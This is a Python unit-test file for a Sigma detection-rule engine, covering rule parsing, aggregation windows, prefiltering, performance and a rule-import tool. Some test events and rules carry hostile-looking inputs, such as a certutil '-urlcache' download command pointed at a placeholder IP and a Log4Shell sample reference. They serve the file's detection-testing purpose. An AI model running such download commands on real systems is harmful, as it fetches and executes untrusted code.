    def test_rule_list(self):
        lst = self.eng.rule_list()
        self.assertEqual(len(lst), len(self.eng.rules))
        for k in ("id", "title", "level", "logsource", "file", "enabled"):
            self.assertIn(k, lst[0])


class TestEngineBehaviour(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp()

    def tearDown(self):
        shutil.rmtree(self.tmp, ignore_errors=True)

    GOOD = """
title: 테스트 규칙
id: 11111111-1111-4111-8111-111111111111
level: high
tags: [attack.execution, attack.t1059]
logsource: {category: webserver}
detection:
  sel: {c-uri|contains: evilstring}
  condition: sel
"""

    def test_malformed_rules_do_not_crash(self):
        write_rule(self.tmp, "good.yml", self.GOOD)
        write_rule(self.tmp, "bad_yaml.yml", "title: [unclosed\n  - : :\n\t")
        write_rule(self.tmp, "list.yml", "- a\n- b\n")
        write_rule(self.tmp, "nodet.yml", "title: x\nlogsource: {category: webserver}\n")
        write_rule(self.tmp, "nocond.yml", "title: x\nlogsource: {category: webserver}\ndetection: {sel: {a: 1}}\n")
        write_rule(self.tmp, "undef.yml", "title: x\nlogsource: {category: webserver}\n"
                                          "detection: {sel: {a: 1}, condition: sel and other}\n")
        write_rule(self.tmp, "badsel.yml", "title: x\nlogsource: {category: webserver}\n"
                                           "detection: {sel: null, condition: sel}\n")
        write_rule(self.tmp, "nested.yml", "title: x\nlogsource: {category: webserver}\n"
                                           "detection: {sel: {a: {b: 1}}, condition: sel}\n")
        write_rule(self.tmp, "badre.yml", "title: x\nlogsource: {category: webserver}\n"
                                          "detection: {sel: {a|re: '(['}, condition: sel}\n")
        write_rule(self.tmp, "nolog.yml", "title: x\ndetection: {sel: {a: 1}, condition: sel}\n")
        with open(os.path.join(self.tmp, "binary.yml"), "wb") as fh:
            fh.write(b"\xff\xfe\x00garbage\x00\x81")
        write_rule(self.tmp, "empty.yml", "")
        write_rule(self.tmp, "notes.txt", "not a rule")
        eng = SigmaEngine([self.tmp, os.path.join(self.tmp, "missing_dir")])
        st = eng.load()
        self.assertEqual(st["loaded"], 1)
        self.assertGreaterEqual(len(st["errors"]), 8)
        self.assertEqual(st["skipped_unsupported"], 1)  # badre: 정규식 컴파일 실패 = 미지원
        self.assertEqual(len(eng.process(web("/x?q=evilstring"))), 1)

    def test_aggregation_and_correlation_skipped(self):
        write_rule(self.tmp, "agg.yml", """
title: 집계
logsource: {category: webserver}
detection:
  sel: {sc-status: 404}
  condition: sel | count() by c-ip > 20
""")  # timeframe 없는 집계는 미지원 (timeframe 이 있으면 지원: AggregationTests)
        write_rule(self.tmp, "corr.yml", """
title: 상관
correlation:
  type: event_count
  rules: [x]
  group-by: [c-ip]
  timespan: 5m
  condition: {gte: 10}
""")
        write_rule(self.tmp, "aws.yml", """
title: 클라우드
logsource: {product: aws, service: cloudtrail}
detection: {sel: {eventName: x}, condition: sel}
""")
        write_rule(self.tmp, "good.yml", self.GOOD)
        st = SigmaEngine([self.tmp]).load()
        self.assertEqual(st["loaded"], 1)
        self.assertEqual(st["skipped_unsupported"], 3)
        self.assertEqual(st["errors"], [])
        reasons = " ".join(st["unsupported_reasons"])
        self.assertIn("집계", reasons)
        self.assertIn("상관", reasons)

    def test_multi_document_and_global(self):
        write_rule(self.tmp, "multi.yml", """
title: 첫째
id: 22222222-2222-4222-8222-222222222222
logsource: {category: webserver}
detection: {sel: {c-uri|contains: aaa}, condition: sel}
---
title: 둘째
id: 33333333-3333-4333-8333-333333333333
logsource: {category: webserver}
detection: {sel: {c-uri|contains: bbb}, condition: sel}
""")
        write_rule(self.tmp, "global.yml", """
action: global
title: 공통 제목
logsource: {product: windows}
detection:
  sel_img: {Image|endswith: '\\evil.exe'}
  condition: sel_img and sel_x
---
id: 44444444-4444-4444-8444-444444444444
logsource: {category: process_creation}
detection: {sel_x: {CommandLine|contains: alpha}}
---
id: 55555555-5555-4555-8555-555555555555
logsource: {category: process_creation}
detection: {sel_x: {CommandLine|contains: beta}}
""")
        eng = SigmaEngine([self.tmp])
        st = eng.load()
        self.assertEqual((st["loaded"], st["errors"]), (4, []))
        self.assertEqual(len(eng.process(web("/aaa"))), 1)
        self.assertEqual(len(eng.process(proc("C:\\t\\evil.exe", "evil beta"))), 1)
        self.assertEqual(len(eng.process(proc("C:\\t\\good.exe", "good beta"))), 0)

    def test_min_level_disabled_enabled(self):
        write_rule(self.tmp, "good.yml", self.GOOD)
        write_rule(self.tmp, "low.yml", self.GOOD.replace("level: high", "level: low")
                   .replace("11111111-1111-4111-8111-111111111111", "66666666-6666-4666-8666-666666666666"))
        eng = SigmaEngine([self.tmp], min_level="medium")
        st = eng.load()
        self.assertEqual((st["loaded"], st["skipped_level"]), (1, 1))
        self.assertEqual(len(eng.rule_list()), 2)
        eng = SigmaEngine([self.tmp], disabled_ids={"11111111-1111-4111-8111-111111111111"})
        st = eng.load()
        self.assertEqual((st["loaded"], st["skipped_disabled"]), (1, 1))
        eng = SigmaEngine([self.tmp], enabled=False)
        eng.load()
        self.assertEqual(eng.process(web("/evilstring")), [])

    def test_level_mapping(self):
        for lvl, sev in (("informational", 1), ("low", 1), ("medium", 2), ("high", 3), ("critical", 4)):
            r = SigmaRule(yaml.safe_load(self.GOOD.replace("level: high", f"level: {lvl}")))
            self.assertEqual(r.severity, sev)

    def test_from_config(self):
        eng = SigmaEngine.from_config({"sigma": {"paths": ["rules/sigma"], "min_level": "high",
                                                 "disabled": ["x"]}}, base_dir=ROOT)
        st = eng.load()
        self.assertEqual(st["errors"], [])
        self.assertTrue(all(r.severity >= 3 for r in eng.rules))

    def test_engine_plugin_integration(self):
        """Engine.add_detector 로 붙였을 때 경보가 정상 흐름을 탄다 (IPS 차단 없음)."""
        from sels.engine import Engine

        class St:
            def __init__(self):
                self.alerts = []

            def insert_alert(self, a):
                self.alerts.append(a)
                return len(self.alerts)

            def bump_alert(self, *a):
                pass

        class Nop:
            def __init__(self):
                self.calls = []

            def on_alert(self, a, i):
                self.calls.append(a)

            def submit(self, *a):
                pass

        st, resp = St(), Nop()
        eng = Engine({}, st, Nop(), resp)
        sig = SigmaEngine([RULES_DIR])
        sig.load()
        eng.add_detector(sig)
        eng.ingest_event(POSITIVE["web_log4shell.yml"]())
        sig_alerts = [a for a in st.alerts if a.rule_id.startswith("sigma.")]
        self.assertTrue(sig_alerts)
        self.assertFalse(any(a.block for a in sig_alerts))


class TestPerformance(unittest.TestCase):
    def test_throughput_300_rules(self):
        tmp = tempfile.mkdtemp()
        try:
            n = 0
            for i in range(4):  # 번들 규칙을 새 id 로 4배 복제 -> 300개 이상
                for root, _d, files in (w for d in BUNDLED_DIRS for w in os.walk(d)):
                    for fn in files:
                        if not fn.endswith(".yml"):
                            continue
                        with open(os.path.join(root, fn), encoding="utf-8") as fh:
                            doc = yaml.safe_load(fh)
                        doc["id"] = f"{i:08d}-0000-4000-8000-{n:012d}"
                        n += 1
                        with open(os.path.join(tmp, f"{i}_{fn}"), "w", encoding="utf-8") as fh:
                            yaml.safe_dump(doc, fh, allow_unicode=True)
            eng = SigmaEngine([tmp], min_level="informational")
            st = eng.load()
            self.assertGreaterEqual(st["loaded"], 300)
            self.assertEqual(st["errors"], [])
            events = [web("/products?id=12"), web("/static/app.js"), web("/login", method="POST"),
                      sudo("/usr/bin/apt update"),
                      parse_syslog("Dec  2 10:00:09 web01 sshd[11]: Accepted publickey for a from 10.0.0.2 port 2 ssh2"),
                      proc(S32 + "notepad.exe", "notepad.exe C:\\memo.txt"),
                      winev(4624, IpAddress="10.0.0.3", TargetUserName="kim", LogonType="2"),
                      parse_firewall("Dec  2 10:00:00 fw kernel: [UFW BLOCK] IN=eth0 OUT= SRC=192.0.2.7 "
                                     "DST=10.0.0.5 PROTO=TCP SPT=1 DPT=8080")]
            for ev in events:
                eng.process(ev)  # 캐시 예열
            rounds = 300
            best = float("inf")
            for _ in range(3):
                t0 = time.perf_counter()
                for _ in range(rounds):
                    for ev in events:
                        eng.process(ev)
                best = min(best, (time.perf_counter() - t0) / (rounds * len(events)))
            print(f"\n[Sigma 성능] 규칙 {st['loaded']}개, 이벤트당 평균 {best * 1000:.4f} ms")
            # 평소 0.07~0.12ms. 다른 작업으로 PC 가 바쁠 때 흔들리므로 회귀(수 배 느려짐)만 잡는 상한을 둔다
            limit_ms = float(os.environ.get("SELS_SIGMA_PERF_MS", "0.5"))
            self.assertLess(best * 1000, limit_ms, f"이벤트당 {best * 1000:.3f} ms")
        finally:
            shutil.rmtree(tmp, ignore_errors=True)


class TestImportTool(unittest.TestCase):
    def test_import(self):
        sys.path.insert(0, os.path.join(ROOT, "tools"))
        import import_sigma
        src, dest = tempfile.mkdtemp(), tempfile.mkdtemp()
        try:
            os.makedirs(os.path.join(src, "rules", "windows", "process_creation"))
            os.makedirs(os.path.join(src, "rules", "cloud"))
            os.makedirs(os.path.join(src, "deprecated"))
            write_rule(src, "LICENSE.Detection.Rules.md", "DRL 1.1")
            ok = ("title: Ok\nid: 77777777-7777-4777-8777-777777777777\nstatus: test\nauthor: Someone\n"
                  "license: DRL-1.1\nlogsource: {category: process_creation, product: windows}\n"
                  "detection: {sel: {Image|endswith: '\\x.exe'}, condition: sel}\nlevel: high\n")
            write_rule(os.path.join(src, "rules", "windows", "process_creation"), "ok.yml", ok)
            write_rule(os.path.join(src, "rules", "windows", "process_creation"), "agg.yml",
                       ok.replace("condition: sel", "condition: sel | count() > 5"))
            write_rule(os.path.join(src, "rules", "windows", "process_creation"), "dep.yml",
                       ok.replace("status: test", "status: deprecated"))
            write_rule(os.path.join(src, "rules", "cloud"), "aws.yml",
                       ok.replace("{category: process_creation, product: windows}", "{product: aws}"))
            write_rule(os.path.join(src, "deprecated"), "old.yml", ok)
            rc = import_sigma.main([src, "--dest", dest])
            self.assertEqual(rc, 0)
            with open(os.path.join(dest, "_import_report.json"), encoding="utf-8") as fh:
                rep = json.load(fh)
            self.assertEqual(rep["imported"], 1)
            self.assertEqual(rep["by_reason"].get("집계 조건"), 1)
            self.assertEqual(rep["by_reason"].get("status: deprecated"), 1)
            self.assertEqual(rep["by_reason"].get("대상 외 logsource"), 1)
            copied = os.path.join(dest, "rules", "windows", "process_creation", "ok.yml")
            with open(copied, encoding="utf-8") as fh:
                self.assertEqual(fh.read(), ok)  # 저작자/라이선스 그대로 보존
            self.assertTrue(os.path.isfile(os.path.join(dest, "LICENSE.Detection.Rules.md")))
            st = SigmaEngine([dest]).load()
            self.assertEqual((st["loaded"], st["errors"]), (1, []))
        finally:
            shutil.rmtree(src, ignore_errors=True)
            shutil.rmtree(dest, ignore_errors=True)


class AggregationTests(unittest.TestCase):
    """집계 조건: selection | count() [by f] > N, count(f) by g > N, timeframe 필수."""

    def rule(self, cond, timeframe="1m", sel=None):
        det = {"sel": sel or {"sc-status": 404}, "condition": cond}
        if timeframe is not None:
            det["timeframe"] = timeframe
        return SigmaRule({"title": "집계 시험", "logsource": {"category": "webserver"}, "detection": det})

    def feed(self, rule, events):
        """(이벤트, 시각) 목록을 넣고 경보가 난 순번 목록을 돌려준다."""
        out = []
        for i, (ev, t) in enumerate(events):
            ctx = sigma._Ctx(ev, sigma.event_fields(ev))
            if rule.evaluate(ev, ctx, now=t) is not None:
                out.append(i)
        return out

    def ip_line(self, ip, path="/x", status=404):
        return WebParser()(f'{ip} - - [02/Dec/2026:10:00:00 +0900] "GET {path} HTTP/1.1" {status} 1 "-" "UA"')

    def test_count_by_threshold_once_per_window(self):
        r = self.rule("sel | count() by c-ip > 3")
        a, b = "203.0.113.1", "203.0.113.2"
        evs = [(self.ip_line(a), 0), (self.ip_line(a), 1), (self.ip_line(b), 2), (self.ip_line(a), 3),
               (self.ip_line(a), 4),   # a 의 4번째 → 경보
               (self.ip_line(a), 5),   # 같은 창 안 → 다시 경보 안 함
               (self.ip_line(b), 6), (self.ip_line(b), 7), (self.ip_line(b), 8)]  # b 의 4번째 → 경보
        self.assertEqual(self.feed(r, evs), [4, 8])
        # 창이 지나면 다시 세기 시작
        later = [(self.ip_line(a), 70 + i) for i in range(4)]
        self.assertEqual(self.feed(r, later), [3])

    def test_sliding_window_expiry(self):
        r = self.rule("sel | count() by c-ip > 2", timeframe="10s")
        ip = "198.51.100.7"
        self.assertEqual(self.feed(r, [(self.ip_line(ip), t) for t in (0, 5, 11, 12)]), [3])

    def test_non_matching_events_not_counted(self):
        r = self.rule("sel | count() > 1")
        evs = [(self.ip_line("192.0.2.1", status=200), 0), (self.ip_line("192.0.2.1", status=200), 1),
               (self.ip_line("192.0.2.1"), 2), (self.ip_line("192.0.2.9"), 3)]
        self.assertEqual(self.feed(r, evs), [3])  # by 가 없으면 전체가 한 그룹

    def test_gte_and_base_condition_expression(self):
        r = SigmaRule({"title": "집계 시험", "logsource": {"category": "webserver"},
                       "detection": {"sel": {"sc-status": 404}, "f": {"cs-uri-stem": "/favicon.ico"},
                                     "timeframe": "5m", "condition": "sel and not f | count() by c-ip >= 2"}})
        ip = "192.0.2.5"
        evs = [(self.ip_line(ip, "/favicon.ico"), 0), (self.ip_line(ip, "/favicon.ico"), 1),
               (self.ip_line(ip, "/a"), 2), (self.ip_line(ip, "/b"), 3)]
        self.assertEqual(self.feed(r, evs), [3])
        self.assertTrue(r.match_event(self.ip_line(ip, "/a")))  # match_event 는 집계 없이 조건만

    def test_distinct_count(self):
        r = self.rule("sel | count(cs-uri-stem) by c-ip > 2")
        ip = "203.0.113.50"
        evs = [(self.ip_line(ip, "/a"), 0), (self.ip_line(ip, "/a"), 1), (self.ip_line(ip, "/b"), 2),
               (self.ip_line(ip, "/b"), 3), (self.ip_line("203.0.113.51", "/z"), 4), (self.ip_line(ip, "/c"), 5)]
        self.assertEqual(self.feed(r, evs), [5])

    def test_distinct_count_window(self):
        r = self.rule("sel | count(cs-uri-stem) by c-ip > 1", timeframe="10s")
        ip = "203.0.113.60"
        # /a(0) 은 /b(15) 때 이미 창 밖, /a(16) 은 다시 새 값
        self.assertEqual(self.feed(r, [(self.ip_line(ip, "/a"), 0), (self.ip_line(ip, "/b"), 15),
                                       (self.ip_line(ip, "/a"), 16)]), [2])

    def test_multi_field_group(self):
        r = SigmaRule({"title": "집계 시험", "logsource": {"product": "windows", "service": "security"},
                       "detection": {"sel": {"EventID": 4625}, "timeframe": "1h",
                                     "condition": "sel | count() by IpAddress, TargetUserName > 1"}})
        e1 = winev(4625, IpAddress="192.0.2.1", TargetUserName="a")
        e2 = winev(4625, IpAddress="192.0.2.1", TargetUserName="b")
        self.assertEqual(self.feed(r, [(e1, 0), (e2, 1), (e1, 2)]), [2])

    def test_engine_alert_text_and_samples(self):
        tmp = tempfile.mkdtemp()
        try:
            write_rule(tmp, "agg.yml", """
title: 404 많이 발생
id: 11111111-2222-4333-8444-555555555555
logsource: {category: webserver}
detection:
  sel: {sc-status: 404}
  timeframe: 5m
  condition: sel | count() by c-ip > 2
level: medium
tags: [attack.discovery, attack.t1595]
""")
            eng = SigmaEngine([tmp])
            st = eng.load()
            self.assertEqual((st["loaded"], st["skipped_unsupported"], st["errors"]), (1, 0, []))
            alerts = [a for i in range(5) for a in eng.process(self.ip_line("203.0.113.9", f"/p{i}"))]
            self.assertEqual(len(alerts), 1)
            self.assertIn("집계", alerts[0].description)
            self.assertIn("c-ip='203.0.113.9'", alerts[0].description)
            self.assertEqual(len(alerts[0].samples), 3)
            self.assertFalse(alerts[0].block)
            eng.load()  # 다시 읽으면 상태가 새로 시작
            self.assertEqual(sum(len(eng.process(self.ip_line("203.0.113.9"))) for _ in range(3)), 1)
        finally:
            shutil.rmtree(tmp, ignore_errors=True)

    def test_unsupported_forms(self):
        for cond, tf in [("sel | count() by c-ip > 5", None), ("sel | min(x) by c-ip > 5", "1m"),
                         ("sel | count() by c-ip < 5", "1m"), ("sel | count() = 5", "1m"),
                         ("sel | near other", "1m"), ("sel | count() > 1 | count() > 2", "1m"),
                         ("sel | count() by c-ip > 5", "30d")]:
            with self.assertRaises(SigmaUnsupported, msg=cond):
                self.rule(cond, timeframe=tf)
        with self.assertRaises(SigmaError):
            self.rule("sel | count() > 5", timeframe="5 minutes")
        with self.assertRaises(SigmaError):
            self.rule(" | count() > 5")
        with self.assertRaises(SigmaUnsupported):
            SigmaRule({"title": "x", "logsource": {"category": "webserver"},
                       "detection": {"sel": {"a": 1}, "timeframe": "1m", "condition": ["sel | count() > 1", "sel"]}})

    def test_timeframe_units(self):
        self.assertEqual(sigma.parse_timeframe("30s"), 30)
        self.assertEqual(sigma.parse_timeframe("5m"), 300)
        self.assertEqual(sigma.parse_timeframe("2h"), 7200)
        self.assertEqual(sigma.parse_timeframe("1d"), 86400)

    def test_memory_bounded(self):
        agg = sigma.Aggregation("count() by c-ip > 1000", "1h", max_keys=50)
        for i in range(500):
            ev = self.ip_line(f"10.0.{i // 250}.{i % 250}")
            for _ in range(3):
                agg.feed(sigma._Ctx(ev, sigma.event_fields(ev)), float(i))
        self.assertLessEqual(agg.group_count(), 50)
        g = next(iter(agg._groups.values()))
        self.assertLessEqual(len(g[0]), 1001)
        # 그룹 안의 기록은 (기준+1)개를 넘지 않는다
        small = sigma.Aggregation("count() > 2", "1h")
        ev = self.ip_line("10.0.0.1")
        c = sigma._Ctx(ev, sigma.event_fields(ev))
        for t in range(2):
            small.feed(c, float(t))
        self.assertLessEqual(len(next(iter(small._groups.values()))[0]), 3)

    def test_thread_safety_single_alert(self):
        import threading
        r = self.rule("sel | count() by c-ip > 99", timeframe="1h")
        ev = self.ip_line("192.0.2.77")
        hits = []

        def worker():
            for _ in range(50):
                c = sigma._Ctx(ev, sigma.event_fields(ev))
                if r.evaluate(ev, c, now=1000.0) is not None:
                    hits.append(1)
        ts = [threading.Thread(target=worker) for _ in range(8)]
        for t in ts:
            t.start()
        for t in ts:
            t.join()
        self.assertEqual(len(hits), 1)  # 400건 중 100번째에 한 번만


class PrefilterTests(unittest.TestCase):
    """사전 거르기(EventID/실행 파일 이름 필요조건)는 결과를 바꾸면 안 된다."""

    def pf(self, det):
        return sigma.rule_prefilter(det["condition"], det)

    def test_analysis(self):
        img = {"sel_img": [{"Image|endswith": "\\certutil.exe"}, {"OriginalFileName": "CertUtil.exe"}],
               "sel_cmd": {"CommandLine|contains": "urlcache"}, "condition": "all of sel_*"}
        self.assertEqual(self.pf(img), {("img", "certutil.exe")})
        self.assertEqual(self.pf({"s": {"EventID": [4728, 4732], "X": "y"}, "condition": "s"}),
                         {("eid", "4728"), ("eid", "4732")})
        # 파일 이름이 EventID 보다 좁다
        self.assertEqual(self.pf({"s": {"EventID": 1, "Image": "C:\\W\\a.exe"}, "condition": "s"}), {("img", "a.exe")})
        for det in [
            {"s": {"Image|endswith": "certutil.exe"}, "condition": "s"},           # 구분자 없는 endswith
            {"s": {"Image|contains": "\\certutil"}, "condition": "s"},
            {"s": {"Image|endswith": "\\cert*.exe"}, "condition": "s"},
            {"s": {"Image|endswith": "\\a.exe"}, "condition": "not s"},
            {"a": {"Image|endswith": "\\a.exe"}, "b": {"CommandLine|contains": "x"}, "condition": "a or b"},
            {"a": {"Image|endswith": "\\a.exe"}, "b": {"EventID": 4688}, "condition": "a or b"},  # 종류가 섞인 OR
            {"s": {"Image": None}, "condition": "s"},
            {"s": {"Image|endswith|windash": "\\a.exe"}, "condition": "s"},
            {"s": ["keyword"], "condition": "s"},
            {"s": {"Image|endswith": "\\sub\\"}, "condition": "s"},
        ]:
            self.assertIsNone(self.pf(det), det)
        self.assertEqual(self.pf({"a": {"Image|endswith": "\\a.exe"}, "b": {"OriginalFileName": "b.exe"},
                                  "f": {"User": "x"}, "condition": "(a or b) and not f"}),
                         {("img", "a.exe"), ("img", "b.exe")})
        self.assertEqual(self.pf({"a1": {"Image|endswith": "/apt"}, "a2": {"Image|endswith": "/dpkg"},
                                  "condition": "1 of a*"}), {("img", "apt"), ("img", "dpkg")})
        # 경로가 붙은 endswith 도 마지막 구분자 뒤가 파일 이름
        self.assertEqual(self.pf({"s": {"Image|endswith": ["\\sub\\a.exe", "/usr/bin/apt"]}, "condition": "s"}),
                         {("img", "a.exe"), ("img", "apt")})
        self.assertEqual(sigma.event_prefilter_tokens({"eventid": "1", "image": "c:\\x\\sub\\a.exe"}),
                         [("eid", "1"), ("img", "a.exe")])

    def test_multi_segment_endswith_regression(self):
        """'\\OpenSSH\\ssh.exe' 처럼 구분자가 여러 개인 endswith 도 사전 거르기 후 그대로 탐지돼야 한다."""
        tmp = tempfile.mkdtemp()
        try:
            rules = {
                "img": ("process_creation", {"Image|endswith": "\\OpenSSH\\ssh.exe"}),
                "img2": ("process_creation", {"Image|endswith": ["\\System32\\OpenSSH\\ssh.exe", "/usr/bin/ssh"]}),
                "par": ("process_creation", {"ParentImage|endswith": "\\Microsoft Office\\root\\Office16\\WINWORD.EXE"}),
                "tf": ("file_event", {"TargetFilename|endswith": "\\Start Menu\\Programs\\Startup\\a.lnk"}),
            }
            for name, (cat, sel) in rules.items():
                write_rule(tmp, name + ".yml", yaml.safe_dump(
                    {"title": "regression " + name, "id": f"00000000-0000-4000-8000-0000000000{len(name):02d}{name[:2].encode().hex()}",
                     "logsource": {"product": "windows", "category": cat},
                     "detection": {"sel": sel, "condition": "sel"}, "level": "medium"}, allow_unicode=True))
            eng = SigmaEngine([tmp])
            self.assertEqual(eng.load()["loaded"], 4)
            self.assertEqual({r.title: r.prefilter for r in eng.rules}["regression img"], {("img", "ssh.exe")})
            sysmon = "Microsoft-Windows-Sysmon/Operational"
            ev = winev(1, channel=sysmon, provider="Microsoft-Windows-Sysmon",
                       Image="C:\\Windows\\System32\\OpenSSH\\ssh.exe", CommandLine="ssh a@b",
                       ParentImage="C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE")
            got = sorted(a.title for a in eng.process(ev))
            self.assertEqual(got, ["[Sigma] regression img", "[Sigma] regression img2", "[Sigma] regression par"])
            other = winev(1, channel=sysmon, provider="Microsoft-Windows-Sysmon",
                          Image="C:\\Tools\\ssh.exe", CommandLine="ssh a@b")  # 같은 파일 이름, 다른 경로
            self.assertEqual(eng.process(other), [])
            fe = winev(11, channel=sysmon, provider="Microsoft-Windows-Sysmon", Image="C:\\x\\y.exe",
                       TargetFilename="C:\\Users\\u\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\a.lnk")
            self.assertEqual([a.title for a in eng.process(fe)], ["[Sigma] regression tf"])
        finally:
            shutil.rmtree(tmp, ignore_errors=True)

    def test_engine_same_results_with_and_without_prefilter(self):
        eng = SigmaEngine([RULES_DIR], min_level="informational")
        eng.load()
        self.assertTrue(any(r.prefilter for r in eng.rules))
        events = [mk() for mk in POSITIVE.values()] + [mk() for mk in NEGATIVE]
        events += [sysmon1("C:\\X\\CERTUTIL.EXE", "certutil -urlcache -f http://192.0.2.1/a a"),
                   sysmon1("/usr/bin/certutil.exe", "certutil -urlcache -f http://192.0.2.1/a a"),
                   winev(4688, NewProcessName="C:\\W\\a.exe", CommandLine="x", ParentProcessName="y"),
                   winev(4720, TargetUserName="u1")]
        try:
            sys.path.insert(0, os.path.join(ROOT, "tools"))
            from sigma_build import load_benign
            events += [e for _, e in load_benign()][:1500]
        except Exception:  # noqa: BLE001  정상 로그 모음이 없어도 시험은 돈다
            pass

        def run(e):
            return [[a.rule_id for a in e.process(ev)] for ev in events]
        with_pf = run(eng)
        # 집계(count) 규칙은 상태를 기억하므로, 같은 엔진을 두 번 돌리지 않고 새 엔진에서 사전 필터만 끈다
        eng2 = SigmaEngine([RULES_DIR], min_level="informational")
        eng2.load()
        for r in eng2.rules:
            r.prefilter = None
        eng2._state[1].clear()
        without = run(eng2)
        self.assertEqual(with_pf, without)
        self.assertGreater(sum(map(len, with_pf)), 50)


if __name__ == "__main__":
    unittest.main()
